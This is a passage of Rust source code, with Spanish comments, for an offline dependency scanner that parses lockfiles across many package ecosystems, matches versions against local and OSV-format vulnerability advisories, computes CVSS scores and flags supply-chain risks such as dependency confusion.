//! Motor SCA offline F4: parsea lockfiles de multiples ecosistemas, contrasta
//! versiones con la base local de avisos (embebida + importada por proyecto o
//! por archivo), marca dependencias directas/transitivas y detecta riesgos de
//! cadena de suministro (sin fijar version, registros alternativos, scripts de
//! instalacion y confusion de dependencias).

use crate::util::{
    file_name, is_comment_line, normalized_package, parse_version, read_text_limited,
    relative_path, truncate_chars, version_from_text, version_lt, walk_repo_files,
    MAX_TEXT_BYTES,
};
use crate::{DependencyInventory, NativeFinding};
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashMap, HashSet, VecDeque};
use std::fs;
use std::io::Read;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;
use std::time::Duration;
use serde_json::Value;

const ADVISORIES_JSON: &str = include_str!("../../../packs/advisories.offline.json");
const BUILTIN_ORIGIN: &str = "advisories.offline.json";
const PROJECT_ADVISORIES_PATH: &str = ".compliance-harness/advisories.json";
const MAX_LOCKFILE_BYTES: u64 = MAX_TEXT_BYTES * 16;
const MAX_BUILD_FILE_BYTES: u64 = MAX_TEXT_BYTES * 2;
const MAX_DEPENDENCIES: usize = 2000;
const MAX_ADVISORIES: usize = 5000;
const MAX_ADVISORY_FILE_BYTES: usize = 2_000_000;

#[derive(Debug, Clone, Deserialize)]
#[serde(rename_all = "camelCase")]
struct Advisory {
    id: String,
    ecosystem: String,
    package: String,
    title: String,
    severity: String,
    vulnerable_below: String,
    #[serde(default)]
    vulnerable_from: Option<String>,
    remediation: String,
    reference: String,
    #[serde(default)]
    cwe: Option<String>,
    #[serde(default)]
    cvss: Option<f64>,
    #[serde(default)]
    vector: Option<String>,
    #[serde(skip)]
    origin: String,
}

#[derive(Debug, Clone)]
struct ParsedAdvisories {
    version: String,
    advisories: Vec<Advisory>,
    warnings: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AdvisoryImportSummary {
    pub version: String,
    pub count: usize,
    pub ecosystems: Vec<String>,
    pub warnings: Vec<String>,
}

#[derive(Debug, Clone, Serialize)]
#[serde(rename_all = "camelCase")]
pub struct AdvisoryStatus {
    pub builtin_version: String,
    pub builtin_count: usize,
    pub imported_count: usize,
    pub imported_version: Option<String>,
    pub imported_path: Option<String>,
    pub error: Option<String>,
}

impl ParsedAdvisories {
    fn summary(&self) -> AdvisoryImportSummary {
        let mut ecosystems: BTreeSet<String> = BTreeSet::new();
        for advisory in &self.advisories {
            ecosystems.insert(advisory.ecosystem.clone());
        }
        AdvisoryImportSummary {
            version: self.version.clone(),
            count: self.advisories.len(),
            ecosystems: ecosystems.into_iter().collect(),
            warnings: self.warnings.clone(),
        }
    }
}

pub struct ScaOutcome {
    pub findings: Vec<NativeFinding>,
    pub observations: Vec<String>,
    pub dependencies: Vec<DependencyInventory>,
}

pub fn assess(root: &Path) -> ScaOutcome {
    assess_with_imports(root, &[])
}

pub fn assess_with_imports(root: &Path, import_paths: &[String]) -> ScaOutcome {
    let mut findings: Vec<NativeFinding> = Vec::new();
    let mut observations: Vec<String> = Vec::new();
    let mut dependencies: Vec<DependencyInventory> = Vec::new();

    // ------------------------------------------------------------------
    // Bases de avisos: embebida + proyecto + importadas por ruta
    // ------------------------------------------------------------------
    let builtin = match parse_advisories(ADVISORIES_JSON, BUILTIN_ORIGIN) {
        Ok(parsed) => parsed,
        Err(error) => {
            observations.push(format!(
                "Base de avisos embebida inválida ({error}); se continúa sin avisos locales."
            ));
            ParsedAdvisories {
                version: "desconocida".to_string(),
                advisories: Vec::new(),
                warnings: Vec::new(),
            }
        }
    };
    let builtin_version = builtin.version.clone();
    let builtin_count = builtin.advisories.len();
    let mut advisories = builtin.advisories;

    let mut imported_count = 0usize;
    let project_path = root.join(PROJECT_ADVISORIES_PATH);
    if project_path.is_file() {
        match load_advisory_file(&project_path, PROJECT_ADVISORIES_PATH) {
            Ok(parsed) => {
                imported_count += parsed.advisories.len();
                merge_advisories(&mut advisories, parsed.advisories);
                observations.extend(parsed.warnings);
                observations.push(format!(
                    "Avisos importados de {PROJECT_ADVISORIES_PATH}: {} entrada(s) (versión {}).",
                    imported_count,
                    parsed.version
                ));
            }
            Err(error) => observations.push(format!(
                "No se pudo importar {PROJECT_ADVISORIES_PATH}: {error}"
            )),
        }
    }
    for raw_path in import_paths {
        let trimmed = raw_path.trim();
        if trimmed.is_empty() {
            continue;
        }
        let path = Path::new(trimmed);
        let label = file_name(path);
        let label = if label.is_empty() {
            "avisos-importados.json".to_string()
        } else {
            label
        };
        match load_advisory_file(path, &label) {
            Ok(parsed) => {
                let count = parsed.advisories.len();
                imported_count += count;
                merge_advisories(&mut advisories, parsed.advisories);
                observations.extend(parsed.warnings);
                observations.push(format!(
                    "Avisos importados de {}: {} entrada(s) (versión {}).",
                    label, count, parsed.version
                ));
            }
            Err(error) => observations.push(format!(
                "No se pudo importar la base de avisos {}: {error}",
                label
            )),
        }
    }
    if advisories.len() > MAX_ADVISORIES {
        advisories.truncate(MAX_ADVISORIES);
    }
    observations.push(format!(
        "Base de avisos: {} ({} aviso(s) embebido(s)) + {} aviso(s) importado(s); {} activo(s).",
        builtin_version,
        builtin_count,
        imported_count,
        advisories.len()
    ));

    // ------------------------------------------------------------------
    // Inventario de dependencias
    // ------------------------------------------------------------------
    let files = walk_repo_files(root, 20_000);
    let all_rels: Vec<String> = files
        .iter()
        .map(|path| relative_path(root, path).replace('\\', "/"))
        .collect();
    let mut seen_dependencies: HashSet<(String, String, String, String)> = HashSet::new();
    let mut lockfiles_found = 0usize;
    let mut truncated_dependencies = false;

    for path in &files {
        let rel = relative_path(root, path).replace('\\', "/");
        let name = file_name(path);
        let lower = name.to_ascii_lowercase();
        if !is_lockfile_name(&lower) {
            continue;
        }
        let parsed = parse_lockfile(root, path, &rel, &lower);
        if !parsed.is_empty() {
            lockfiles_found += 1;
            observations.push(format!(
                "{}: {} dependencia(s) inventariada(s).",
                rel,
                parsed.len()
            ));
        }
        for dependency in parsed {
            add_dependency(
                &mut dependencies,
                &mut seen_dependencies,
                &mut truncated_dependencies,
                dependency,
            );
        }
    }

    if lockfiles_found == 0 {
        observations.push(
            "No se encontraron lockfiles compatibles (Gemfile.lock, package-lock.json, yarn.lock, pnpm-lock.yaml, requirements*.txt, pyproject.toml, uv.lock, Pipfile.lock, poetry.lock, composer.lock, go.mod, Cargo.lock, packages.lock.json, *.csproj, deno.lock, bun.lockb, gradle.lockfile, packages.config, Podfile.lock, mix.lock, pubspec.lock)."
                .to_string(),
        );
    }

    // ------------------------------------------------------------------
    // Coincidencia con avisos
    // ------------------------------------------------------------------
    let mut seen_advisories: HashSet<(String, String, String, String)> = HashSet::new();
    for dependency in &dependencies {
        let Some(version) = parse_version(&dependency.version) else {
            continue;
        };
        for advisory in &advisories {
            if !advisory.ecosystem.eq_ignore_ascii_case(&dependency.ecosystem) {
                continue;
            }
            if normalized_package(&advisory.package) != normalized_package(&dependency.name) {
                continue;
            }
            let Some(below) = parse_version(&advisory.vulnerable_below) else {
                continue;
            };
            if !version_lt(&version, &below) {
                continue;
            }
            if let Some(from) = &advisory.vulnerable_from {
                if let Some(from_version) = parse_version(from) {
                    if version_lt(&version, &from_version) {
                        continue;
                    }
                }
            }
            let key = (
                advisory.id.clone(),
                dependency.name.clone(),
                dependency.version.clone(),
                dependency.source.clone(),
            );
            if !seen_advisories.insert(key) {
                continue;
            }
            let relation = match dependency.direct {
                Some(true) => "directa",
                Some(false) => "transitiva",
                None => "relación no determinada",
            };
            let range = match &advisory.vulnerable_from {
                Some(from) => format!(">= {} y < {}", from, advisory.vulnerable_below),
                None => format!("< {}", advisory.vulnerable_below),
            };
            let mut detail = format!(
                "{} Aviso {}; afecta versiones {} ({}).",
                advisory.title, advisory.id, range, advisory.reference
            );
            if let Some(cvss) = advisory.cvss {
                detail.push_str(&format!(" CVSS {:.1}.", cvss));
            }
            if let Some(vector) = &advisory.vector {
                if !vector.trim().is_empty() {
                    detail.push_str(&format!(" Vector {}.", vector.trim()));
                }
            }
            detail.push_str(&format!(
                " Dependencia {}",
                relation
            ));
            if let Some(path) = &dependency.path {
                detail.push_str(&format!(" (ruta: {})", path));
            }
            detail.push_str(&format!(". Fuente: {}.", advisory.origin));
            let evidence = format!(
                "{}: {} {} ({}) — aviso {}",
                dependency.source, dependency.name, dependency.version, relation, advisory.id
            );
            let mut finding = NativeFinding::new(
                "sca",
                "sca",
                format!(
                    "Dependencia vulnerable: {} {} ({})",
                    dependency.name, dependency.version, advisory.id
                ),
                &advisory.severity,
                "confirmed",
                detail,
                advisory.remediation.clone(),
            )
            .evidence(evidence)
            .at_file(dependency.source.clone(), None)
            .control("CORE-CHECK-001")
            .source(&advisory.origin);
            if let Some(cwe) = &advisory.cwe {
                if !cwe.trim().is_empty() {
                    finding = finding.cwe(cwe.trim());
                }
            }
            findings.push(finding);
        }
    }

    if truncated_dependencies {
        observations.push(format!(
            "Inventario de dependencias truncado a {MAX_DEPENDENCIES} entradas."
        ));
    }
    let direct_count = dependencies
        .iter()
        .filter(|dependency| dependency.direct == Some(true))
        .count();
    let transitive_count = dependencies
        .iter()
        .filter(|dependency| dependency.direct == Some(false))
        .count();
    if !dependencies.is_empty() {
        observations.push(format!(
            "Dependencias: {} directas, {} transitivas y {} sin relación determinada ({} en total).",
            direct_count,
            transitive_count,
            dependencies.len().saturating_sub(direct_count + transitive_count),
            dependencies.len()
        ));
    }

    // ------------------------------------------------------------------
    // Cadena de suministro: manifiestos, registros, scripts y confusión
    // ------------------------------------------------------------------
    let npm_scopes = collect_npm_scope_registries(root, &files);
    for path in &files {
        let rel = relative_path(root, path).replace('\\', "/");
        let name = file_name(path);
        let lower = name.to_ascii_lowercase();
        let parent_locked = |candidates: &[&str]| -> bool {
            let parent = parent_rel(&rel);
            all_rels.iter().any(|other| {
                if parent_rel(other) != parent {
                    return false;
                }
                let other_name = other.rsplit('/').next().unwrap_or(other).to_ascii_lowercase();
                candidates.iter().any(|candidate| other_name == *candidate)
            })
        };
        if lower == "package.json" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_package_json(
                    &rel,
                    &content,
                    parent_locked(&["package-lock.json", "yarn.lock", "pnpm-lock.yaml", "bun.lockb", "bun.lock"]),
                ));
            }
        } else if name == "Gemfile" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_gemfile(
                    &rel,
                    &content,
                    parent_locked(&["Gemfile.lock"]),
                ));
            }
        } else if lower.starts_with("requirements") && lower.ends_with(".txt") {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_requirements(&rel, &content));
            }
        } else if lower == "pyproject.toml" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_pyproject(
                    &rel,
                    &content,
                    parent_locked(&["poetry.lock", "uv.lock", "Pipfile.lock"]),
                ));
            }
        } else if name == "Pipfile" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_pipfile(
                    &rel,
                    &content,
                    parent_locked(&["Pipfile.lock"]),
                ));
            }
        } else if name == "setup.py" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_setup_py(&rel, &content));
            }
        } else if name == "composer.json" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_composer_json(
                    &rel,
                    &content,
                    parent_locked(&["composer.lock"]),
                ));
            }
        } else if name == "Cargo.toml" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_cargo_toml(
                    &rel,
                    &content,
                    parent_locked(&["Cargo.lock"]),
                ));
            }
        } else if name == "build.gradle" || name == "build.gradle.kts" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_gradle_build(&rel, &content));
            }
        } else if lower == "nuget.config" {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_nuget_config(&rel, &content));
            }
        } else if matches!(
            lower.as_str(),
            ".npmrc" | ".yarnrc" | ".yarnrc.yml" | ".gemrc" | "pip.conf" | "pip.ini"
        ) {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_manager_config(&rel, &lower, &content));
            }
        } else if lower.ends_with(".toml") && (rel.ends_with(".cargo/config.toml") || rel == ".cargo/config.toml") {
            if let Some(content) = read_text_limited(path, MAX_BUILD_FILE_BYTES) {
                findings.extend(check_cargo_registry_config(&rel, &content));
            }
        }
    }
    findings.extend(check_dependency_confusion(
        root,
        &files,
        &npm_scopes,
    ));

    ScaOutcome {
        findings,
        observations,
        dependencies,
    }
}

/// Resumen de una importacion/validacion de avisos sin exponer valores raros.
pub fn parse_advisory_json(content: &str, origin: &str) -> Result<AdvisoryImportSummary, String> {
    let parsed = parse_advisories(content, origin)?;
    if parsed.advisories.is_empty() {
        return Err("El archivo no contiene avisos válidos.".to_string());
    }
    Ok(parsed.summary())
}

/// Estado de la base de avisos embebida y de la importada globalmente.
pub fn advisory_status(imported_path: Option<&Path>) -> AdvisoryStatus {
    let builtin = parse_advisories(ADVISORIES_JSON, BUILTIN_ORIGIN).unwrap_or(ParsedAdvisories {
        version: "desconocida".to_string(),
        advisories: Vec::new(),
        warnings: Vec::new(),
    });
    let mut status = AdvisoryStatus {
        builtin_version: builtin.version.clone(),
        builtin_count: builtin.advisories.len(),
        imported_count: 0,
        imported_version: None,
        imported_path: imported_path.map(|path| path.to_string_lossy().to_string()),
        error: None,
    };
    if let Some(path) = imported_path {
        if path.is_file() {
            match load_advisory_file(path, "advisories.imported.json") {
                Ok(parsed) => {
                    status.imported_count = parsed.advisories.len();
                    status.imported_version = Some(parsed.version);
                }
                Err(error) => status.error = Some(error),
            }
        }
    }
    status
}

fn load_advisory_file(path: &Path, origin: &str) -> Result<ParsedAdvisories, String> {
    let metadata = fs::metadata(path).map_err(|error| format!("no se pudo leer el archivo: {error}"))?;
    if !metadata.is_file() {
        return Err("la ruta no es un archivo".to_string());
    }
    if metadata.len() as usize > MAX_ADVISORY_FILE_BYTES {
        return Err(format!(
            "el archivo supera el límite de {} KB",
            MAX_ADVISORY_FILE_BYTES / 1024
        ));
    }
    let content = fs::read_to_string(path)
        .map_err(|error| format!("el archivo no es texto UTF-8 válido: {error}"))?;
    parse_advisories(&content, origin)
}

fn merge_advisories(base: &mut Vec<Advisory>, incoming: Vec<Advisory>) {
    let incoming_keys: HashSet<(String, String, String)> = incoming
        .iter()
        .map(|advisory| {
            (
                advisory.id.to_ascii_lowercase(),
                advisory.ecosystem.to_ascii_lowercase(),
                normalized_package(&advisory.package),
            )
        })
        .collect();
    base.retain(|advisory| {
        !incoming_keys.contains(&(
            advisory.id.to_ascii_lowercase(),
            advisory.ecosystem.to_ascii_lowercase(),
            normalized_package(&advisory.package),
        ))
    });
    base.extend(incoming);
}

fn parse_advisories(content: &str, origin: &str) -> Result<ParsedAdvisories, String> {
    let value: Value = serde_json::from_str(content)
        .map_err(|error| format!("JSON inválido: {error}"))?;
    let mut warnings = Vec::new();
    let (version, items, osv_mode) = match &value {
        Value::Object(object) => {
            let version = object
                .get("version")
                .and_then(|item| item.as_str())
                .unwrap_or("custom")
                .to_string();
            let items = object
                .get("advisories")
                .and_then(|item| item.as_array())
                .ok_or_else(|| "el objeto debe contener la lista 'advisories'".to_string())?
                .clone();
            (version, items, false)
        }
        Value::Array(items) => {
            let osv_mode = items
                .first()
                .map(|item| item.get("affected").is_some())
                .unwrap_or(false);
            ("importada".to_string(), items.clone(), osv_mode)
        }
        _ => return Err("se esperaba un objeto con 'advisories' o un arreglo JSON".to_string()),
    };
    let mut advisories: Vec<Advisory> = Vec::new();
    if osv_mode {
        for item in &items {
            if advisories.len() >= MAX_ADVISORIES {
                warnings.push(format!(
                    "Se alcanzó el límite de {MAX_ADVISORIES} avisos importados; el resto se ignoró."
                ));
                break;
            }
            let before = advisories.len();
            parse_osv_advisory(item, origin, &mut advisories, &mut warnings);
            let _ = before;
        }
    } else {
        for (index, item) in items.iter().enumerate() {
            if advisories.len() >= MAX_ADVISORIES {
                warnings.push(format!(
                    "Se alcanzó el límite de {MAX_ADVISORIES} avisos importados; el resto se ignoró."
                ));
                break;
            }
            match serde_json::from_value::<Advisory>(item.clone()) {
                Ok(mut advisory) => {
                    if advisory.id.trim().is_empty()
                        || advisory.ecosystem.trim().is_empty()
                        || advisory.package.trim().is_empty()
                        || parse_version(&advisory.vulnerable_below).is_none()
                    {
                        warnings.push(format!(
                            "Aviso #{} ignorado: id, ecosystem, package y vulnerableBelow son obligatorios/válidos.",
                            index + 1
                        ));
                        continue;
                    }
                    advisory.ecosystem = map_ecosystem(&advisory.ecosystem);
                    if advisory.severity.trim().is_empty() {
                        advisory.severity = "MEDIUM".to_string();
                    }
                    advisory.severity = normalize_severity(&advisory.severity);
                    advisory.origin = origin.to_string();
                    advisories.push(advisory);
                }
                Err(error) => warnings.push(format!("Aviso #{} inválido: {error}", index + 1)),
            }
        }
    }
    Ok(ParsedAdvisories {
        version,
        advisories,
        warnings,
    })
}

fn normalize_severity(raw: &str) -> String {
    match raw.trim().to_ascii_uppercase().as_str() {
        "CRITICAL" => "CRITICAL",
        "HIGH" | "IMPORTANT" => "HIGH",
        "MODERATE" | "MEDIUM" => "MEDIUM",
        "LOW" => "LOW",
        _ => "MEDIUM",
    }
    .to_string()
}

fn severity_from_score(score: f64) -> &'static str {
    if score >= 9.0 {
        "CRITICAL"
    } else if score >= 7.0 {
        "HIGH"
    } else if score >= 4.0 {
        "MEDIUM"
    } else if score > 0.0 {
        "LOW"
    } else {
        "MEDIUM"
    }
}

fn map_ecosystem(raw: &str) -> String {
    match raw.trim().to_ascii_lowercase().as_str() {
        "npm" => "npm",
        "pypi" | "pip" => "pypi",
        "rubygems" | "ruby" => "rubygems",
        "crates.io" | "cargo" => "crates.io",
        "go" | "golang" => "golang",
        "nuget" => "nuget",
        "packagist" | "composer" => "packagist",
        "pub" => "pub",
        "hex" => "hex",
        "maven" => "maven",
        "cocoapods" | "swifturl" => "cocoapods",
        "jsr" => "jsr",
        "github actions" => "github-actions",
        other => other,
    }
    .to_string()
}

fn parse_osv_advisory(
    item: &Value,
    origin: &str,
    out: &mut Vec<Advisory>,
    warnings: &mut Vec<String>,
) {
    let Some(id) = item.get("id").and_then(|v| v.as_str()).map(str::trim).filter(|v| !v.is_empty()) else {
        warnings.push("Aviso OSV ignorado: falta 'id'.".to_string());
        return;
    };
    let title = item
        .get("summary")
        .and_then(|v| v.as_str())
        .map(str::trim)
        .filter(|v| !v.is_empty())
        .or_else(|| {
            item.get("details")
                .and_then(|v| v.as_str())
                .map(|text| text.lines().next().unwrap_or("").trim())
                .filter(|v| !v.is_empty())
        })
        .unwrap_or(id)
        .to_string();
    let mut cvss: Option<f64> = None;
    let mut vector: Option<String> = None;
    if let Some(severities) = item.get("severity").and_then(|v| v.as_array()) {
        for severity in severities {
            let Some(score) = severity.get("score").and_then(|v| v.as_str()) else {
                continue;
            };
            if score.trim().to_ascii_uppercase().starts_with("CVSS:") {
                if vector.is_none() {
                    vector = Some(score.trim().to_string());
                }
                if cvss.is_none() {
                    cvss = cvss3_base_score(score);
                }
            } else if let Ok(value) = score.trim().parse::<f64>() {
                if cvss.is_none() {
                    cvss = Some(value);
                }
            }
        }
    }
    let db_severity = item
        .get("database_specific")
        .and_then(|v| v.get("severity"))
        .and_then(|v| v.as_str())
        .map(normalize_severity);
    let severity = db_severity.unwrap_or_else(|| {
        cvss.map(|score| severity_from_score(score).to_string())
            .unwrap_or_else(|| "MEDIUM".to_string())
    });
    let cwe = extract_osv_cwe(item);
    let reference = item
        .get("references")
        .and_then(|v| v.as_array())
        .and_then(|refs| {
            refs.iter()
                .find_map(|entry| entry.get("url").and_then(|v| v.as_str()))
        })
        .map(str::to_string)
        .unwrap_or_else(|| format!("https://osv.dev/vulnerability/{id}"));
    let Some(affected) = item.get("affected").and_then(|v| v.as_array()) else {
        warnings.push(format!("Aviso OSV {id} ignorado: falta 'affected'."));
        return;
    };
    let mut emitted = 0usize;
    for affect in affected {
        let Some(package) = affect.get("package") else {
            continue;
        };
        let package_name = package.get("name").and_then(|v| v.as_str()).unwrap_or("").trim();
        let ecosystem = package.get("ecosystem").and_then(|v| v.as_str()).unwrap_or("").trim();
        if package_name.is_empty() || ecosystem.is_empty() {
            continue;
        }
        let mut ranges_found = false;
        if let Some(ranges) = affect.get("ranges").and_then(|v| v.as_array()) {
            for range in ranges {
                let range_type = range.get("type").and_then(|v| v.as_str()).unwrap_or("SEMVER");
                if !matches!(range_type.to_ascii_uppercase().as_str(), "SEMVER" | "ECOSYSTEM" | "GIT") {
                    continue;
                }
                let Some(events) = range.get("events").and_then(|v| v.as_array()) else {
                    continue;
                };
                let mut introduced: Option<String> = None;
                for event in events {
                    if let Some(value) = event.get("introduced").and_then(|v| v.as_str()) {
                        introduced = Some(value.trim().to_string());
                    }
                    if let Some(fixed) = event.get("fixed").and_then(|v| v.as_str()) {
                        let fixed = fixed.trim();
                        if parse_version(fixed).is_none() {
                            continue;
                        }
                        let from = introduced
                            .take()
                            .filter(|value| value != "0" && parse_version(value).is_some());
                        let advisory = Advisory {
                            id: id.to_string(),
                            ecosystem: map_ecosystem(ecosystem),
                            package: package_name.to_string(),
                            title: title.clone(),
                            severity: severity.clone(),
                            vulnerable_below: fixed.to_string(),
                            vulnerable_from: from,
                            remediation: format!(
                                "Actualiza {} a {} o superior y revisa el aviso {}.",
                                package_name, fixed, id
                            ),
                            reference: reference.clone(),
                            cwe: cwe.clone(),
                            cvss,
                            vector: vector.clone(),
                            origin: origin.to_string(),
                        };
                        ranges_found = true;
                        emitted += 1;
                        out.push(advisory);
                    }
                }
            }
        }
        if !ranges_found && affect.get("versions").and_then(|v| v.as_array()).is_some() {
            // OSV con lista explicita de versiones afectadas: se aproxima con
            // el maximo de las versiones listadas + 1 como cota superior.
            let mut versions: Vec<Vec<u64>> = affect
                .get("versions")
                .and_then(|v| v.as_array())
                .map(|list| {
                    list.iter()
                        .filter_map(|entry| entry.as_str().and_then(parse_version))
                        .collect()
                })
                .unwrap_or_default();
            versions.sort();
            if let Some(max) = versions.last_mut() {
                max[0] = max[0].saturating_add(1);
                for part in max.iter_mut().skip(1) {
                    *part = 0;
                }
                let bound = max
                    .iter()
                    .map(|part| part.to_string())
                    .collect::<Vec<_>>()
                    .join(".");
                warnings.push(format!(
                    "Aviso OSV {id}: rango por lista de versiones aproximado a < {bound}."
                ));
                emitted += 1;
                out.push(Advisory {
                    id: id.to_string(),
                    ecosystem: map_ecosystem(ecosystem),
                    package: package_name.to_string(),
                    title: title.clone(),
                    severity: severity.clone(),
                    vulnerable_below: bound,
                    vulnerable_from: versions
                        .first()
                        .map(|parts| parts.iter().map(|part| part.to_string()).collect::<Vec<_>>().join(".")),
                    remediation: format!(
                        "Actualiza {} y revisa el aviso {}.",
                        package_name, id
                    ),
                    reference: reference.clone(),
                    cwe: cwe.clone(),
                    cvss,
                    vector: vector.clone(),
                    origin: origin.to_string(),
                });
            }
        }
    }
    if emitted == 0 {
        warnings.push(format!(
            "Aviso OSV {id} ignorado: sin rango corregido (fixed) aplicable."
        ));
    }
}

fn extract_osv_cwe(item: &Value) -> Option<String> {
    let from_list = |value: &Value| -> Option<String> {
        value
            .as_array()
            .and_then(|list| list.iter().filter_map(|entry| entry.as_str()).next())
            .map(str::to_string)
    };
    item.get("database_specific")
        .and_then(|db| db.get("cwe_ids"))
        .and_then(from_list)
        .or_else(|| {
            item.get("affected")
                .and_then(|v| v.as_array())
                .and_then(|list| {
                    list.iter().find_map(|entry| {
                        entry
                            .get("database_specific")
                            .and_then(|db| db.get("cwe_ids"))
                            .and_then(from_list)
                    })
                })
        })
}

/// Puntaje base CVSS 3.0/3.1 a partir del vector (redondeo al alza a 1 decimal).
fn cvss3_base_score(vector: &str) -> Option<f64> {
    let mut metrics: HashMap<&str, &str> = HashMap::new();
    for part in vector.split('/') {
        if let Some((key, value)) = part.split_once(':') {
            metrics.insert(key.trim(), value.trim());
        }
    }
    if !metrics.contains_key("AV") && !metrics.contains_key("C") {
        return None;
    }
    let scope_changed = metrics.get("S").copied() == Some("C");
    let av = match metrics.get("AV").copied()? {
        "N" => 0.85,
        "A" => 0.62,
        "L" => 0.55,
        "P" => 0.20,
        _ => return None,
    };
    let ac = match metrics.get("AC").copied()? {
        "L" => 0.77,
        "H" => 0.44,
        _ => return None,
    };
    let pr = match metrics.get("PR").copied()? {
        "N" => 0.85,
        "L" if scope_changed => 0.68,
        "L" => 0.62,
        "H" if scope_changed => 0.50,
        "H" => 0.27,
        _ => return None,
    };
    let ui = match metrics.get("UI").copied()? {
        "N" => 0.85,
        "R" => 0.62,
        _ => return None,
    };
    let cia = |key: &str| -> Option<f64> {
        match metrics.get(key).copied()? {
            "H" => Some(0.56),
            "L" => Some(0.22),
            "N" => Some(0.0),
            _ => None,
        }
    };
    let c = cia("C")?;
    let i = cia("I")?;
    let a = cia("A")?;
    let iss = 1.0 - ((1.0 - c) * (1.0 - i) * (1.0 - a));
    let impact = if scope_changed {
        7.52 * (iss - 0.029) - 3.25 * (iss - 0.02).powi(15)
    } else {
        6.42 * iss
    };
    if impact <= 0.0 {
        return Some(0.0);
    }
    let exploitability = 8.22 * av * ac * pr * ui;
    let raw = if scope_changed {
        (1.08 * (impact + exploitability)).min(10.0)
    } else {
        (impact + exploitability).min(10.0)
    };
    Some(((raw * 10.0).ceil() / 10.0).clamp(0.0, 10.0))
}

// ---------------------------------------------------------------------------
// Carga de lockfiles
// ---------------------------------------------------------------------------

fn is_lockfile_name(lower: &str) -> bool {
    matches!(
        lower,
        "gemfile.lock"
            | "package-lock.json"
            | "yarn.lock"
            | "pnpm-lock.yaml"
            | "pnpm-lock.yml"
            | "composer.lock"
            | "go.mod"
            | "cargo.lock"
            | "packages.lock.json"
            | "pyproject.toml"
            | "uv.lock"
            | "pipfile.lock"
            | "poetry.lock"
            | "deno.lock"
            | "bun.lockb"
            | "bun.lock"
            | "gradle.lockfile"
            | "packages.config"
            | "podfile.lock"
            | "mix.lock"
            | "pubspec.lock"
    ) || (lower.starts_with("requirements") && lower.ends_with(".txt"))
        || lower.ends_with(".csproj")
}

fn parse_lockfile(root: &Path, path: &Path, rel: &str, lower_name: &str) -> Vec<DependencyInventory> {
    if lower_name == "bun.lockb" {
        let Ok(bytes) = fs::read(path) else {
            return Vec::new();
        };
        if bytes.len() as u64 > MAX_LOCKFILE_BYTES {
            return Vec::new();
        }
        let direct = npm_direct_names(root, rel);
        return parse_bun_lockb(&bytes, rel, direct.as_ref());
    }
    let Some(content) = read_text_limited(path, MAX_LOCKFILE_BYTES) else {
        return Vec::new();
    };
    match lower_name {
        "gemfile.lock" => parse_gemfile_lock(&content, rel),
        "package-lock.json" => {
            let direct = npm_direct_names(root, rel);
            parse_package_lock_with_direct(&content, rel, direct.as_ref())
        }
        "yarn.lock" => {
            let direct = npm_direct_names(root, rel);
            parse_yarn_lock_with_direct(&content, rel, direct.as_ref())
        }
        "pnpm-lock.yaml" | "pnpm-lock.yml" => {
            let direct = npm_direct_names(root, rel);
            parse_pnpm_lock_with_direct(&content, rel, direct.as_ref())
        }
        "requirements" => parse_requirements(&content, rel),
        "composer.lock" => {
            let direct = composer_direct_names(root, rel);
            parse_composer_lock_with_direct(&content, rel, direct.as_ref())
        }
        "go.mod" => parse_go_mod(&content, rel),
        "cargo.lock" => {
            let direct = cargo_direct_names(root, rel);
            parse_cargo_lock_with_direct(&content, rel, direct.as_ref())
        }
        "packages.lock.json" => parse_packages_lock(&content, rel),
        "pyproject.toml" => parse_pyproject(&content, rel),
        "uv.lock" => {
            let direct = python_direct_names(root, rel);
            parse_uv_lock(&content, rel, direct.as_ref())
        }
        "pipfile.lock" => {
            let direct = python_direct_names(root, rel);
            parse_pipfile_lock_with_direct(&content, rel, direct.as_ref())
        }
        "poetry.lock" => {
            let direct = python_direct_names(root, rel);
            parse_poetry_lock(&content, rel, direct.as_ref())
        }
        "deno.lock" => {
            let direct = deno_direct_names(root, rel);
            parse_deno_lock(&content, rel, direct.as_ref())
        }
        "bun.lock" => {
            let direct = npm_direct_names(root, rel);
            parse_bun_lock_text(&content, rel, direct.as_ref())
        }
        "gradle.lockfile" => {
            let direct = gradle_direct_names(root, rel);
            parse_gradle_lockfile(&content, rel, direct.as_ref())
        }
        "packages.config" => parse_packages_config(&content, rel),
        "podfile.lock" => parse_podfile_lock(&content, rel),
        "mix.lock" => {
            let direct = mix_direct_names(root, rel);
            parse_mix_lock(&content, rel, direct.as_ref())
        }
        "pubspec.lock" => parse_pubspec_lock(&content, rel),
        other if other.starts_with("requirements") && other.ends_with(".txt") => {
            parse_requirements(&content, rel)
        }
        other if other.ends_with(".csproj") => parse_csproj(&content, rel),
        _ => Vec::new(),
    }
}

fn add_dependency(
    dependencies: &mut Vec<DependencyInventory>,
    seen: &mut HashSet<(String, String, String, String)>,
    truncated: &mut bool,
    incoming: DependencyInventory,
) {
    let key = (
        incoming.ecosystem.clone(),
        normalized_package(&incoming.name),
        incoming.version.clone(),
        incoming.source.clone(),
    );
    if seen.insert(key.clone()) {
        if dependencies.len() >= MAX_DEPENDENCIES {
            *truncated = true;
            return;
        }
        dependencies.push(incoming);
        return;
    }
    if let Some(existing) = dependencies.iter_mut().find(|item| {
        item.ecosystem == key.0
            && normalized_package(&item.name) == key.1
            && item.version == key.2
            && item.source == key.3
    }) {
        if incoming.direct == Some(true) {
            existing.direct = Some(true);
        } else if existing.direct.is_none() && incoming.direct.is_some() {
